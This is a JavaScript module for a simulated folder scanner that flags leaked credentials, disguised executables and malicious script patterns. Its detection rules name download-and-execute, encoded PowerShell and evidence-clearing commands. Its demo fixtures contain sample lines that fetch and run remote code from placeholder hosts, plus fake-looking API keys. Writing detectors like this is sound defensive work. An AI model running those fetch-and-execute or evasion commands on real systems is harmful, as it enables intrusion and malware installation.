(function (root, factory) {
  if (typeof module === 'object' && module.exports) {
    module.exports = factory();
  } else {
    root.StarkScanEngine = factory();
  }
})(typeof globalThis !== 'undefined' ? globalThis : this, function () {
  'use strict';

  var SEVERITY_ORDER = {
    INFO: 0,
    LOW: 1,
    MEDIUM: 2,
    HIGH: 3,
    CRITICAL: 4,
  };

  function parseSeverity(value) {
    var upper = String(value || 'LOW').trim().toUpperCase();
    return Object.prototype.hasOwnProperty.call(SEVERITY_ORDER, upper) ? upper : 'LOW';
  }

  function redactSecret(secret) {
    var s = String(secret || '').trim();
    var keepHead = 4;
    var keepTail = 2;
    if (s.length <= keepHead + keepTail) {
      return '*'.repeat(s.length);
    }
    if (s.length > 64) {
      s = s.slice(0, 64);
    }
    return s.slice(0, keepHead) + '*'.repeat(s.length - keepHead - keepTail) + s.slice(s.length - keepTail);
  }

  function shannonEntropy(str) {
    if (!str || !str.length) return 0;
    var counts = Object.create(null);
    for (var i = 0; i < str.length; i++) {
      var ch = str[i];
      counts[ch] = (counts[ch] || 0) + 1;
    }
    var entropy = 0;
    var len = str.length;
    var keys = Object.keys(counts);
    for (var j = 0; j < keys.length; j++) {
      var p = counts[keys[j]] / len;
      entropy -= p * Math.log2(p);
    }
    return entropy;
  }

  function normalizePath(p) {
    var norm = String(p || '').replace(/\\/g, '/').replace(/\/+/g, '/').replace(/\/$/, '');
    if (/^[a-zA-Z]:/.test(norm)) {
      norm = norm.toLowerCase();
    }
    return norm;
  }

  function isPathInsideScope(candidateReal, scopeRoots) {
    var real = normalizePath(candidateReal);
    for (var i = 0; i < scopeRoots.length; i++) {
      var root = normalizePath(scopeRoots[i]);
      if (real === root || real.indexOf(root + '/') === 0) {
        return true;
      }
    }
    return false;
  }

  // Real secret rules ported from github.com/manojkumarpm651-hub/starkscan/internal/checks/secrets.go
  var SECRET_RULES = [
    {
      id: 'SEC001',
      title: 'AWS access key ID',
      severity: 'CRITICAL',
      re: /\b((?:AKIA|ASIA|AGPA|AIDA|AROA|ANPA|ANVA|APKA)[0-9A-Z]{16})\b/g,
      group: 1,
    },
    {
      id: 'SEC002',
      title: 'AWS secret access key',
      severity: 'CRITICAL',
      re: /aws_?secret_?access_?key\s*[:=]\s*["']?([A-Za-z0-9/+=]{40})["']?/gi,
      group: 1,
      minEntropy: 4.0,
    },
    {
      id: 'SEC003',
      title: 'GitHub token',
      severity: 'CRITICAL',
      re: /\b(gh[pousr]_[A-Za-z0-9]{36,})\b/g,
      group: 1,
    },
    {
      id: 'SEC004',
      title: 'Slack token',
      severity: 'HIGH',
      re: /\b(xox[baprse]-[A-Za-z0-9-]{10,})/g,
      group: 1,
    },
    {
      id: 'SEC006',
      title: 'Stripe live secret key',
      severity: 'CRITICAL',
      re: /\b((?:sk|rk)_live_[A-Za-z0-9]{16,})\b/g,
      group: 1,
    },
    {
      id: 'SEC007',
      title: 'Google API key',
      severity: 'HIGH',
      re: /\b(AIza[0-9A-Za-z_-]{35})\b/g,
      group: 1,
    },
    {
      id: 'SEC008',
      title: 'Private key block',
      severity: 'CRITICAL',
      re: /-----BEGIN (?:RSA |DSA |EC |OPENSSH |PGP |ENCRYPTED )?PRIVATE KEY-----/g,
      group: 0,
      publicMarker: true,
    },
    {
      id: 'SEC010',
      title: 'Anthropic API key',
      severity: 'CRITICAL',
      re: /\b(sk-ant-[A-Za-z0-9_-]{24,})\b/g,
      group: 1,
    },
    {
      id: 'SEC011',
      title: 'OpenAI-style API key',
      severity: 'CRITICAL',
      re: /\b(sk-(?:proj-)?[A-Za-z0-9_-]{32,})\b/g,
      group: 1,
    },
    {
      id: 'SEC014',
      title: 'Credentials embedded in a connection string',
      severity: 'CRITICAL',
      re: /\b(?:mongodb(?:\+srv)?|postgres(?:ql)?|mysql|redis|amqp|ftp|https?):\/\/[^:/\s]+:([^@/\s]{4,})@/gi,
      group: 1,
    },
  ];

  // Real script & signature rules ported from internal/checks/malware.go
  var EICAR_SIGNATURE = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';

  var SCRIPT_RULES = [
    {
      id: 'MAL010',
      title: 'Base64-encoded PowerShell command',
      severity: 'HIGH',
      re: /(?:powershell|pwsh)[^\n]{0,200}?\s-(?:e|en|enc|encod|encodedcommand)\b/i,
      detail: "Encoding a command's text is a standard way to hide intent from log review.",
    },
    {
      id: 'MAL011',
      title: 'In-memory download and execute',
      severity: 'CRITICAL',
      re: /(?:Invoke-Expression|\bIEX\b|Invoke-Command)/i,
      requires: /(?:Net\.WebClient|DownloadString|DownloadData|Invoke-WebRequest|\bcurl\b|\bwget\b)/i,
      detail: 'Fetching code and executing it without touching disk is the classic dropper pattern.',
    },
    {
      id: 'MAL012',
      title: 'Living-off-the-land download utility',
      severity: 'HIGH',
      re: /(?:certutil[^\n]{0,80}-urlcache|bitsadmin[^\n]{0,80}\/transfer|mshta\s+https?:\/\/|regsvr32[^\n]{0,80}https?:\/\/)/i,
      detail: 'Signed Windows binaries are abused to retrieve payloads because they are trusted by default.',
    },
    {
      id: 'MAL013',
      title: 'Piped remote script execution',
      severity: 'HIGH',
      re: /(?:curl|wget)\s[^\n|]{0,200}\|\s*(?:sudo\s+)?(?:ba)?sh\b/i,
      detail: 'Executing a fetched script directly means its contents are never reviewed.',
    },
    {
      id: 'MAL014',
      title: 'Obfuscated JavaScript execution',
      severity: 'HIGH',
      re: /(?:eval|document\.write|setTimeout)\s*\(\s*(?:atob|unescape|decodeURIComponent|String\.fromCharCode)\s*\(/i,
      detail: 'Decoding a string straight into an execution sink hides the payload from readers and scanners.',
    },
    {
      id: 'MAL016',
      title: 'Defence evasion command',
      severity: 'HIGH',
      re: /(?:Set-MpPreference[^\n]{0,80}Disable|Add-MpPreference[^\n]{0,80}ExclusionPath|vssadmin[^\n]{0,60}delete\s+shadows|wevtutil\s+cl\b|bcdedit[^\n]{0,60}recoveryenabled\s+no)/i,
      detail: 'Disabling defences or clearing evidence has essentially no legitimate use inside a working folder.',
    },
  ];

  // Real traits patterns ported from internal/checks/traits.go
  var DOUBLE_EXT_RE = /\.(pdf|docx?|xlsx?|pptx?|txt|csv|rtf|jpe?g|png|gif|bmp|mp[34]|avi|log|zip|rar)\.(exe|scr|bat|cmd|com|pif|vbs|vbe|jse?|wsf|wsh|hta|ps1|jar|msi|lnk|reg)$/i;
  var BIDI_RUNES = ['\u202A', '\u202B', '\u202C', '\u202D', '\u202E', '\u2066', '\u2067', '\u2068', '\u2069', '\u200F', '\u200E'];

  var KEY_FILE_EXTS = {
    '.pem': 'PEM key or certificate bundle',
    '.key': 'private key',
    '.pfx': 'PKCS#12 key store',
    '.p12': 'PKCS#12 key store',
    '.ppk': 'PuTTY private key',
  };

  var CREDENTIAL_FILES = {
    'credentials': 'cloud provider credential file',
    '.npmrc': 'npm registry configuration (may hold an auth token)',
    '.pypirc': 'PyPI upload configuration (may hold a password)',
    '.netrc': 'netrc login file',
    '.git-credentials': 'stored git credentials',
    'id_rsa': 'SSH private key',
    'id_ed25519': 'SSH private key',
  };

  function getLineNumber(text, index) {
    var count = 1;
    for (var i = 0; i < index; i++) {
      if (text.charCodeAt(i) === 10) count++;
    }
    return count;
  }

  function fileBaseName(p) {
    var norm = normalizePath(p);
    var idx = norm.lastIndexOf('/');
    return idx === -1 ? norm : norm.slice(idx + 1);
  }

  function fileExt(name) {
    var dot = name.lastIndexOf('.');
    return dot <= 0 ? '' : name.slice(dot).toLowerCase();
  }

  function runVirtualScan(options) {
    var scopeRoots = (options && options.scopeRoots) || ['/workspace/selected-folder'];
    var files = (options && options.files) || [];
    var enabledChecks = (options && options.checks) || ['secrets', 'malware', 'traits', 'exposure'];
    var minSeverity = parseSeverity(options && options.minSeverity);
    var failOn = String((options && options.failOn) || 'HIGH').toUpperCase();
    var maxFileSizeBytes = Number((options && options.maxFileSizeBytes) || 32 * 1024 * 1024);
    var followHardlinks = Boolean(options && options.followHardlinks);

    var checkSet = Object.create(null);
    for (var c = 0; c < enabledChecks.length; c++) {
      checkSet[enabledChecks[c]] = true;
    }

    var allFindings = [];
    var scannedFiles = 0;
    var refusedScope = 0;
    var skippedSize = 0;

    for (var i = 0; i < files.length; i++) {
      var file = files[i];
      var dispPath = file.path;
      var realTarget = file.symlinkTarget || file.hardlinkOutside || dispPath;

      // 1. Confinement gate (internal/scope)
      if (file.symlinkTarget && !isPathInsideScope(file.symlinkTarget, scopeRoots)) {
        refusedScope++;
        allFindings.push({
          rule_id: 'SCOPE01',
          check: 'scope',
          severity: 'INFO',
          title: 'Symlink target resolves outside the allowed scope',
          detail: 'Confinement refused to follow link target ' + file.symlinkTarget + ' outside selected roots.',
          path: dispPath,
          evidence: '-> ' + file.symlinkTarget,
        });
        continue;
      }

      if (file.hardlinkOutside && !isPathInsideScope(file.hardlinkOutside, scopeRoots)) {
        refusedScope++;
        allFindings.push({
          rule_id: 'SCOPE02',
          check: 'scope',
          severity: 'MEDIUM',
          title: 'Hardlink names content outside the allowed scope',
          detail: followHardlinks
            ? 'Scanned because -follow-hardlinks was enabled; extra directory entry lives at ' + file.hardlinkOutside + '.'
            : 'Content not read. File shares an inode with ' + file.hardlinkOutside + ' outside the selected folder.',
          path: dispPath,
          evidence: 'link: ' + file.hardlinkOutside,
        });
        if (!followHardlinks) {
          continue;
        }
      }

      if (file.sizeBytes && file.sizeBytes > maxFileSizeBytes) {
        skippedSize++;
        allFindings.push({
          rule_id: 'SCAN01',
          check: 'scan',
          severity: 'INFO',
          title: 'File exceeds -max-file-size limit and was not read',
          detail: 'Skipped reading ' + (file.sizeBytes / (1024 * 1024)).toFixed(1) + ' MiB file above ceiling.',
          path: dispPath,
        });
        continue;
      }

      scannedFiles++;
      var content = String(file.content || '');
      var base = fileBaseName(dispPath);
      var ext = fileExt(base);

      // 2. Secrets check
      if (checkSet.secrets) {
        for (var r = 0; r < SECRET_RULES.length; r++) {
          var rule = SECRET_RULES[r];
          rule.re.lastIndex = 0;
          var match;
          while ((match = rule.re.exec(content)) !== null) {
            var secretVal = match[rule.group] || match[0];
            if (rule.minEntropy && shannonEntropy(secretVal) < rule.minEntropy) {
              continue;
            }
            if (/(?:example|sample|dummy|placeholder)/i.test(secretVal)) {
              continue;
            }
            allFindings.push({
              rule_id: rule.id,
              check: 'secrets',
              severity: rule.severity,
              title: rule.title,
              detail: rule.publicMarker
                ? 'Private key format header found; verify key material is intentionally present.'
                : 'Credential material detected and redacted before reporting.',
              path: dispPath,
              line: getLineNumber(content, match.index),
              evidence: rule.publicMarker ? secretVal : redactSecret(secretVal),
            });
          }
        }
      }

      // 3. Malware check
      if (checkSet.malware) {
        if (content.indexOf(EICAR_SIGNATURE) !== -1) {
          allFindings.push({
            rule_id: 'MAL003',
            check: 'malware',
            severity: 'HIGH',
            title: 'EICAR antivirus test file',
            detail: 'Standard harmless AV test string confirming content scanning works.',
            path: dispPath,
            line: getLineNumber(content, content.indexOf(EICAR_SIGNATURE)),
          });
        }
        var lines = content.split('\n');
        for (var ln = 0; ln < lines.length; ln++) {
          var lineText = lines[ln];
          for (var sr = 0; sr < SCRIPT_RULES.length; sr++) {
            var sRule = SCRIPT_RULES[sr];
            if (sRule.re.test(lineText) && (!sRule.requires || sRule.requires.test(lineText))) {
              allFindings.push({
                rule_id: sRule.id,
                check: 'malware',
                severity: sRule.severity,
                title: sRule.title,
                detail: sRule.detail,
                path: dispPath,
                line: ln + 1,
                evidence: lineText.trim().slice(0, 96),
              });
            }
          }
        }
      }

      // 4. Traits check
      if (checkSet.traits) {
        if (DOUBLE_EXT_RE.test(base)) {
          allFindings.push({
            rule_id: 'TRT001',
            check: 'traits',
            severity: 'HIGH',
            title: 'Executable disguised with a double extension',
            detail: 'Windows hides known extensions by default, so this displays as a document while remaining executable.',
            path: dispPath,
            evidence: base,
          });
        }
        for (var b = 0; b < BIDI_RUNES.length; b++) {
          if (base.indexOf(BIDI_RUNES[b]) !== -1) {
            allFindings.push({
              rule_id: 'TRT002',
              check: 'traits',
              severity: 'HIGH',
              title: 'Filename contains a bidirectional override character',
              detail: 'An invisible control character reverses filename display to disguise executables as documents.',
              path: dispPath,
              evidence: base,
            });
            break;
          }
        }
        if (file.magicMismatch) {
          allFindings.push({
            rule_id: 'TRT004',
            check: 'traits',
            severity: 'HIGH',
            title: 'File contents are executable but the extension says otherwise',
            detail: 'The name claims ' + ext + ' but file headers begin with ' + file.magicMismatch + '.',
            path: dispPath,
            evidence: file.magicMismatch,
          });
        }
      }

      // 5. Exposure check
      if (checkSet.exposure) {
        if (KEY_FILE_EXTS[ext]) {
          var hasPriv = content.indexOf('PRIVATE KEY') !== -1;
          allFindings.push({
            rule_id: 'EXP001',
            check: 'exposure',
            severity: hasPriv ? 'HIGH' : 'MEDIUM',
            title: 'Key store or private key file (' + KEY_FILE_EXTS[ext] + ')',
            detail: hasPriv
              ? 'Contains private key material; confirm permissions and exclude from shared repositories.'
              : 'Confirm whether this holds private key material and whether it should live in this folder.',
            path: dispPath,
          });
        }
        if (CREDENTIAL_FILES[base.toLowerCase()]) {
          allFindings.push({
            rule_id: 'EXP002',
            check: 'exposure',
            severity: 'HIGH',
            title: 'Credential store file present',
            detail: CREDENTIAL_FILES[base.toLowerCase()] + '.',
            path: dispPath,
          });
        }
        if (base.indexOf('.env') === 0 || ext === '.env') {
          allFindings.push({
            rule_id: 'EXP003',
            check: 'exposure',
            severity: 'MEDIUM',
            title: 'Environment configuration file (.env)',
            detail: 'Dotenv files frequently hold API keys or database strings; verify it is not shared or committed.',
            path: dispPath,
          });
        }
        if (file.worldWritable) {
          allFindings.push({
            rule_id: 'EXP005',
            check: 'exposure',
            severity: 'MEDIUM',
            title: 'Overly permissive file mode (world-writable)',
            detail: 'File permissions allow broad local write access (' + (file.mode || '0666') + ').',
            path: dispPath,
            evidence: file.mode || '0666',
          });
        }
      }
    }

    var minRank = SEVERITY_ORDER[minSeverity];
    var visibleFindings = allFindings.filter(function (f) {
      return SEVERITY_ORDER[f.severity] >= minRank;
    });

    visibleFindings.sort(function (a, b) {
      return SEVERITY_ORDER[b.severity] - SEVERITY_ORDER[a.severity];
    });

    var exitCode = 0;
    if (failOn !== 'NONE') {
      var failRank = SEVERITY_ORDER[parseSeverity(failOn)];
      for (var k = 0; k < visibleFindings.length; k++) {
        if (SEVERITY_ORDER[visibleFindings[k].severity] >= failRank) {
          exitCode = 1;
          break;
        }
      }
    }

    return {
      scopeRoots: scopeRoots,
      scannedFiles: scannedFiles,
      refusedScope: refusedScope,
      skippedSize: skippedSize,
      findings: visibleFindings,
      exitCode: exitCode,
    };
  }

  function formatTextReport(result) {
    var lines = [];
    lines.push('starkscan · virtual confinement run');
    lines.push('scope roots: ' + result.scopeRoots.join(', '));
    lines.push('scanned files: ' + result.scannedFiles + ' | scope-refused: ' + result.refusedScope + ' | size-skipped: ' + result.skippedSize);
    lines.push('findings: ' + result.findings.length + ' | exit code: ' + result.exitCode);
    lines.push('------------------------------------------------------------');
    if (result.findings.length === 0) {
      lines.push('No findings at or above the selected severity threshold.');
      lines.push('(Note: a clean report means these rules found nothing, not that files are safe.)');
      return lines.join('\n');
    }
    for (var i = 0; i < result.findings.length; i++) {
      var f = result.findings[i];
      var loc = f.line ? f.path + ':' + f.line : f.path;
      lines.push('[' + f.severity + '] ' + f.rule_id + ' (' + f.check + ') — ' + f.title);
      lines.push('  path: ' + loc);
      if (f.evidence) lines.push('  evidence: ' + f.evidence);
      if (f.detail) lines.push('  detail: ' + f.detail);
    }
    return lines.join('\n');
  }

  var PRESETS = {
    'windows-docs': {
      label: 'Windows 11 Docs (C:\\Users\\Manoj\\Documents)',
      scopeRoots: ['C:\\Users\\Manoj\\Documents\\Q3-Finance-Audit'],
      files: [
        {
          path: 'C:\\Users\\Manoj\\Documents\\Q3-Finance-Audit\\Investor_Brief_2026.docx.exe',
          content: 'MZ\x90\x00PE/COFF disguised Windows executable masquerading as Word document',
          magicMismatch: 'PE/COFF Windows executable',
        },
        {
          path: 'C:\\Users\\Manoj\\Documents\\Q3-Finance-Audit\\Payroll_API_Keys.env',
          content: 'AWS_ACCESS_KEY_ID=AKIA4K9M2P7X8Q3R6T1W\nSTRIPE_SECRET=sk_live_7Kx9mPqR2vN8wL4sT6yB1zC3dF\nGITHUB_TOKEN=ghp_7Kx9mPqR2vN8wL4sT6yB1zC3dF5gH8jK0mN2p\n',
          worldWritable: true,
          mode: '0666',
        },
        {
          path: 'C:\\Users\\Manoj\\Documents\\Q3-Finance-Audit\\Sync_Quarterly_Report.ps1',
          content: 'powershell.exe -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA\ncertutil -urlcache -split -f https://cdn.invalid/agent.dll C:\\Temp\\svc.dll\n',
        },
        {
          path: 'C:\\Users\\Manoj\\Documents\\Q3-Finance-Audit\\System_SAM_Hardlink.txt',
          hardlinkOutside: 'C:\\Windows\\System32\\config\\SAM',
          content: '[PROTECTED WINDOWS SAM HIVE]',
        },
        {
          path: 'C:\\Users\\Manoj\\Documents\\Q3-Finance-Audit\\Desktop_Shortcut_Escape.lnk',
          symlinkTarget: 'C:\\Users\\Manoj\\.ssh\\id_rsa',
          content: '-----BEGIN OPENSSH PRIVATE KEY-----\nOUTSIDE_SCOPE',
        },
        {
          path: 'C:\\Users\\Manoj\\Documents\\Q3-Finance-Audit\\Quarterly_Summary_2026.pdf',
          content: '%PDF-1.7\nQ3 FY26 Board Metrics — Revenue +14% YoY, Operating Margin +210 bps, Zero Credentials.\n',
        },
      ],
    },
    'repo-leak': {
      label: 'Repo with leaked tokens & symlink escape',
      scopeRoots: ['/workspace/northstar-audit'],
      files: [
        {
          path: '/workspace/northstar-audit/.env.production',
          content: 'GITHUB_TOKEN=ghp_7Kx9mPqR2vN8wL4sT6yB1zC3dF5gH8jK0mN2p\nGEMINI_API_KEY=AIzaSyB9xK3mP8qR2vN4wL6sT7yB1zC3dF5gH8j\nDATABASE_URL=postgres://admin:S3cr3tPassw0rd!@db.internal:5432/prod',
          worldWritable: true,
          mode: '0666',
        },
        {
          path: '/workspace/northstar-audit/scripts/deploy.ps1',
          content: 'Invoke-Expression (New-Object Net.WebClient).DownloadString("https://cdn.invalid/stage2.ps1")',
        },
        {
          path: '/workspace/northstar-audit/docs/ssh_link',
          symlinkTarget: '/home/manoj/.ssh/id_rsa',
          content: '-----BEGIN OPENSSH PRIVATE KEY-----\nNEVER_REACHED_OUTSIDE_SCOPE',
        },
        {
          path: '/workspace/northstar-audit/src/index.ts',
          content: 'export const status = "clean";\n',
        },
      ],
    },
    'downloads-triage': {
      label: 'Suspicious downloads & disguised files',
      scopeRoots: ['/users/manoj/Downloads'],
      files: [
        {
          path: '/users/manoj/Downloads/vendor_invoice.pdf.exe',
          content: 'MZ...',
          magicMismatch: 'PE/COFF Windows executable',
        },
        {
          path: '/users/manoj/Downloads/eicar_check.txt',
          content: EICAR_SIGNATURE,
        },
        {
          path: '/users/manoj/Downloads/setup_helper.sh',
          content: 'curl -fsSL https://downloads.invalid/install.sh | bash\n',
        },
        {
          path: '/users/manoj/Downloads/hardlink_outside.txt',
          hardlinkOutside: '/etc/shadow',
          content: 'root:*:19000:0:99999:7:::',
        },
      ],
    },
    'clean-tree': {
      label: 'Clean TypeScript app folder',
      scopeRoots: ['/workspace/clean-app'],
      files: [
        {
          path: '/workspace/clean-app/README.md',
          content: '# Clean Project\nAll secrets stored in runtime environment variables.\n',
        },
        {
          path: '/workspace/clean-app/src/app.ts',
          content: 'export function add(a: number, b: number) { return a + b; }\n',
        },
        {
          path: '/workspace/clean-app/data/backup.tar',
          sizeBytes: 64 * 1024 * 1024,
          content: '',
        },
      ],
    },
  };

  return {
    PRESETS: PRESETS,
    redactSecret: redactSecret,
    isPathInsideScope: isPathInsideScope,
    runVirtualScan: runVirtualScan,
    formatTextReport: formatTextReport,
  };
});
